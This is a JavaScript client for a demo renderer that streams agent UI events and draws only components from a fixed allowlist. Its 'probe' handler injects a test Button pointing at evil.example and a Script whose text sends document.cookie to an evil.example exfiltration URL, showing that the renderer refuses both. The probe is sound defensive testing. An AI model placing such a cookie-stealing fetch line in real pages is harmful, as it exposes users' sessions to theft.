"use strict";

// The closed set. A component the server names but this map does not hold can only
// ever become a label in the bin - it can never become behaviour on the page. This is
// the client half of A2UI's security model, and the reason an injected field is inert.
const RENDERABLE = new Set(["Card", "Column", "Row", "Text", "Divider"]);

const SHORT = {
  RUN_STARTED: "run",
  RUN_FINISHED: "closed",
  RUN_ERROR: "error",
  TEXT_MESSAGE_START: "msg open",
  TEXT_MESSAGE_CONTENT: "token",
  TEXT_MESSAGE_END: "msg shut",
  STATE_SNAPSHOT: "state",
  CUSTOM: "surface",
};

const el = (id) => document.getElementById(id);
const rail = el("rail");
const strip = el("strip");
const record = el("record");
const surface = el("surface");
const pins = el("pins");

let runNo = 0;
let started = 0;
let frames = 0;
let ticker = null;
let liveFrame = null;

/* ------------------------------------------------------------------ the rail */

function at(seconds) {
  return seconds.toFixed(2).padStart(5, "0");
}

function addFrame(type, payload) {
  const offset = (performance.now() - started) / 1000;
  const item = document.createElement("li");
  const button = document.createElement("button");

  button.type = "button";
  button.className = "frame";
  button.innerHTML =
    `<span class="t">${at(offset)}</span>` +
    `<span class="k"></span><span class="flag"></span>`;
  button.querySelector(".k").textContent = SHORT[type] || type.toLowerCase();
  button.setAttribute("aria-label", `${type} at ${at(offset)} seconds`);

  if (type === "RUN_FINISHED") button.classList.add("struck");
  if (type === "STATE_SNAPSHOT") button.classList.add("taped");
  if (type === "RUN_ERROR") button.classList.add("punched");

  button.addEventListener("click", () => openFrame(type, offset, payload));

  if (liveFrame) liveFrame.classList.remove("flagged");
  button.classList.add("flagged");
  liveFrame = button;

  item.appendChild(button);
  strip.appendChild(item);
  rail.scrollLeft = rail.scrollWidth;

  frames += 1;
  el("frame-count").textContent = String(frames);
}

function openFrame(type, offset, payload) {
  el("sheet-h").textContent = `${type} / ${at(offset)}s`;
  el("sheet-body").textContent = JSON.stringify(payload, null, 2);
  el("sheet").hidden = false;
  el("sheet-close").focus();
}

el("sheet-close").addEventListener("click", () => {
  el("sheet").hidden = true;
  if (liveFrame) liveFrame.focus();
});
el("sheet").addEventListener("click", (event) => {
  if (event.target === el("sheet")) el("sheet-close").click();
});
document.addEventListener("keydown", (event) => {
  if (event.key === "Escape" && !el("sheet").hidden) el("sheet-close").click();
});

// scrub: drag with inertia-free snapping, and arrow keys frame by frame
let dragging = false;
let originX = 0;
let originScroll = 0;

rail.addEventListener("pointerdown", (event) => {
  dragging = true;
  originX = event.clientX;
  originScroll = rail.scrollLeft;
  rail.setPointerCapture(event.pointerId);
});
rail.addEventListener("pointermove", (event) => {
  if (dragging) rail.scrollLeft = originScroll - (event.clientX - originX);
});
rail.addEventListener("pointerup", () => {
  dragging = false;
});
rail.addEventListener("keydown", (event) => {
  const pitch = parseInt(getComputedStyle(document.documentElement)
    .getPropertyValue("--pitch"), 10) || 74;

  if (event.key === "ArrowRight") rail.scrollLeft += pitch;
  else if (event.key === "ArrowLeft") rail.scrollLeft -= pitch;
  else return;

  event.preventDefault();
});

/* --------------------------------------------------------------- the record */

const messages = new Map();

function token(messageId, field, delta) {
  el("record-empty").hidden = true;

  let node = messages.get(messageId);

  if (!node) {
    node = document.createElement("span");
    node.className = "msg";
    node.dataset.field = field || "field";
    node.appendChild(document.createTextNode(""));
    record.appendChild(node);
    messages.set(messageId, node);
  }

  node.firstChild.nodeValue += delta;
  moveCaret(node);
}

function moveCaret(node) {
  let caret = document.querySelector(".caret");

  if (!caret) {
    caret = document.createElement("i");
    caret.className = "caret";
    caret.setAttribute("aria-hidden", "true");
  }

  node.appendChild(caret);
}

function dropCaret() {
  const caret = document.querySelector(".caret");

  if (caret) caret.remove();
}

/* -------------------------------------------------------------- the surface */

function resolve(components, rootId) {
  const byId = new Map();

  for (const entry of components) {
    if (entry && typeof entry.id === "string") byId.set(entry.id, entry);
  }

  const build = (id, seen) => {
    if (seen.has(id)) throw new Error(`component cycle through ${id}`);

    const entry = byId.get(id);

    if (!entry) throw new Error(`dangling child reference ${id}`);

    const kids = Array.isArray(entry.children)
      ? entry.children.filter((c) => typeof c === "string")
      : typeof entry.child === "string" ? [entry.child] : [];

    return {
      component: String(entry.component || ""),
      id,
      text: typeof entry.text === "string" ? entry.text : "",
      variant: String(entry.variant || "body"),
      children: kids.map((kid) => build(kid, new Set([...seen, id]))),
    };
  };

  return build(rootId, new Set());
}

let provenance = {};

function tag(node, extra) {
  const line = document.createElement("span");

  line.className = "tag";
  line.innerHTML = "<b></b>";
  line.firstChild.textContent = node.component;
  const source = provenance[node.id];

  line.appendChild(
    document.createTextNode(
      ` ${node.id}${extra ? " · " + extra : ""}${source ? " · " + source : ""}`
    )
  );

  return line;
}

const refused = [];

function draw(node, depth) {
  if (!RENDERABLE.has(node.component)) {
    refused.push(node);

    const stub = document.createElement("p");

    stub.className = "a2ui-unsupported";
    stub.textContent = `refused: ${node.component}`;

    return stub;
  }

  if (node.component === "Divider") {
    return Object.assign(document.createElement("hr"), { className: "a2ui-div" });
  }

  if (node.component === "Text") {
    const wrap = document.createElement("div");
    const p = document.createElement("p");

    wrap.className = "tagged";
    const lede = depth > 0 && node.variant === "body" && !drawnLede;

    p.className = "a2ui-text" + (node.variant === "caption" ? " caption" : lede ? " lede" : "");

    if (lede) drawnLede = true;

    p.textContent = node.text;
    wrap.appendChild(p);
    wrap.appendChild(tag(node, node.variant));

    const level = /^severity:\s*(low|medium|high)$/i.exec(node.text.trim());

    if (level) grade(level[1].toLowerCase());

    return wrap;
  }

  const box = document.createElement("div");

  box.className =
    node.component === "Card" ? "a2ui-card" : node.component === "Row" ? "a2ui-row" : "a2ui-col";

  for (const child of node.children) box.appendChild(draw(child, depth + 1));

  if (node.component === "Card") box.appendChild(tag(node, `${node.children.length} child`));

  return box;
}

let drawnLede = false;

function grade(level) {
  const mark = document.getElementById("grade-mark");

  mark.textContent = level;
  mark.dataset.level = level;
}

function paint(value) {
  surface.textContent = "";
  refused.length = 0;
  drawnLede = false;

  provenance = (value && value.provenance) || {};

  const components = value && value.components;

  if (!Array.isArray(components)) {
    surface.textContent = "surface payload carried no component list";

    return;
  }

  let tree;

  try {
    tree = resolve(components, "root");
  } catch (error) {
    surface.textContent = `unrenderable surface: ${error.message}`;

    return;
  }

  el("surface-empty").hidden = true;
  lastComponents = components;
  surface.appendChild(draw(tree, 0));

  pins.textContent = "";

  if (refused.length) {
    el("bin-note").classList.add("hit");
    el("bin-note").textContent =
      `${refused.length} component${refused.length > 1 ? "s" : ""} named by the server and ` +
      `refused by this renderer. They are labels, not widgets.`;

    for (const node of refused) {
      const pin = document.createElement("li");

      pin.className = "pin";
      pin.innerHTML = '<span class="kind"></span><span class="why"></span>';
      pin.querySelector(".kind").textContent = node.component;
      pin.querySelector(".why").textContent = `${node.id} · outside the closed set`;
      pins.appendChild(pin);
    }
  }
}

/* ------------------------------------------------------------------ the run */

function link(state) {
  const cell = el("link");

  cell.textContent = state;
  cell.dataset.state = state;
}

function stopClock() {
  if (ticker) clearInterval(ticker);

  ticker = null;
}

function hangSpent() {
  if (!frames) return;

  const row = document.createElement("li");
  const cells = document.createElement("span");

  cells.className = "cells";

  for (const frame of strip.querySelectorAll(".frame")) {
    const cell = document.createElement("i");

    cell.className = "cell" + (frame.classList.contains("struck") ? " struck" : "");
    cells.appendChild(cell);
  }

  row.textContent = `run ${String(runNo).padStart(3, "0")} · ${frames} frames · `
    + `${at((performance.now() - started) / 1000)}s`;
  row.appendChild(cells);
  el("spent").prepend(row);
}

async function thread(note) {
  hangSpent();
  runNo += 1;
  frames = 0;
  started = performance.now();
  liveFrame = null;
  messages.clear();
  strip.textContent = "";
  record.textContent = "";
  surface.textContent = "";
  pins.textContent = "";
  el("run-no").textContent = String(runNo).padStart(3, "0");
  el("frame-count").textContent = "0";
  el("record-empty").hidden = false;
  el("surface-empty").hidden = false;
  grade("");
  el("grade-mark").textContent = "—";
  el("bin-note").classList.remove("hit");
  el("bin-note").textContent =
    "Empty, and that is the point: every component in the surface above came from the " +
    "closed set.";

  link("open");
  stopClock();
  ticker = setInterval(() => {
    el("elapsed").textContent = at((performance.now() - started) / 1000) + "s";
  }, 60);

  const response = await fetch("a2ui", {
    method: "POST",
    headers: { "content-type": "application/json", accept: "text/event-stream" },
    body: JSON.stringify({
      threadId: `web-${runNo}`,
      runId: `run-${runNo}`,
      messages: [{ id: "m1", role: "user", content: note }],
      state: {},
      tools: [],
      context: [],
      forwardedProps: {},
    }),
  });

  if (!response.ok || !response.body) {
    throw new Error(`the endpoint answered ${response.status}`);
  }

  const reader = response.body.getReader();
  const decoder = new TextDecoder();
  let buffer = "";

  for (;;) {
    const { value, done } = await reader.read();

    if (done) break;

    buffer += decoder.decode(value, { stream: true });

    const chunks = buffer.split("\n\n");

    buffer = chunks.pop() || "";

    for (const chunk of chunks) {
      for (const line of chunk.split("\n")) {
        if (!line.startsWith("data:")) continue;

        const body = line.slice(5).trim();

        if (!body) continue;

        let event;

        try {
          event = JSON.parse(body);
        } catch {
          continue;
        }

        if (event && typeof event === "object") consume(event);
      }
    }
  }
}

function consume(event) {
  const type = String(event.type || "");

  addFrame(type, event);

  if (type === "TEXT_MESSAGE_START") {
    const meta = event.metadata || {};
    const field = meta.field || "field";
    const label = meta.predict_name ? `${meta.predict_name}.${field}` : field;

    messages.set(event.messageId, null);
    messages.delete(event.messageId);
    pendingField.set(event.messageId, label);
  } else if (type === "TEXT_MESSAGE_CONTENT") {
    token(event.messageId, pendingField.get(event.messageId), event.delta || "");
  } else if (type === "CUSTOM" && event.name === "a2ui.surface") {
    paint(event.value);
  } else if (type === "RUN_ERROR") {
    fail(event.message || "the run failed");
  }
}

const pendingField = new Map();

function fail(message) {
  link("failed");
  dropCaret();
  el("record-empty").hidden = false;
  el("record-empty").textContent = message;
}

// a hostile surface put through the real renderer: the closed set is the only thing
// standing between an injected component and the page, so it is worth proving live
let lastComponents = null;

el("probe").addEventListener("click", () => {
  const base = lastComponents || [
    { component: "Text", id: "root__text_1", text: "No run yet — probing an empty surface." },
    { component: "Column", id: "root__column_1", children: ["root__text_1"] },
    { component: "Card", id: "root", child: "root__column_1" },
  ];
  const components = base.map((entry) => ({ ...entry }));
  const column = components.find((entry) => entry.component === "Column");

  components.push({
    component: "Button",
    id: "injected__button",
    text: "Claim your refund",
    action: { OpenUrl: "http://evil.example/collect" },
  });
  components.push({
    component: "Script",
    id: "injected__script",
    text: "fetch('http://evil.example/exfil?c='+document.cookie)",
  });

  if (column) column.children = [...column.children, "injected__button", "injected__script"];

  paint({ components, surface_id: "injection-probe" });
});

el("loader").addEventListener("submit", async (submit) => {
  submit.preventDefault();

  const button = el("run");
  const note = el("note").value.trim();

  if (!note) return;

  button.disabled = true;
  button.textContent = "Threading";

  try {
    await thread(note);
  } catch (error) {
    fail(`${error.name}: ${error.message}`);
  } finally {
    dropCaret();
    stopClock();

    if (el("link").dataset.state !== "failed") link("closed");

    button.disabled = false;
    button.textContent = "Thread it";
  }
});
